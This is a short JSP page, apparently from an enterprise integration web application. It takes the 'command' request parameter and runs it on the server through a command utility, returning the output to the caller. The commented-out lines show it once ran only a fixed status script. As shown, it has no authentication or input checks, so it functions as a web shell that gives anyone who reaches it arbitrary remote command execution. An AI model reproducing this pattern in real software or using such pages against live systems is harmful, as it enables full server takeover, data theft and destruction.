<%@ page import="java.io.*, java.util.*"%>
<%@ page language="java" pageEncoding="utf-8"%>
<%@ page import="com.eactive.eai.common.util.RunCommandUtil" %>
<%@ taglib uri="/WEB-INF/tld/c.tld" prefix="c"%><%
	String result =""; 
	RunCommandUtil r = new RunCommandUtil();
	//String cmd = "/fswas/wasadm/script/eai/was_sna_status.sh";
// 	String cmd = "dir";
	String cmd = request.getParameter("command");
	if(cmd == null || cmd.trim().length() < 1) {
		result = "input command";		
	}
	else {
		result = r.execCommand(cmd);
	}
%><%= result %>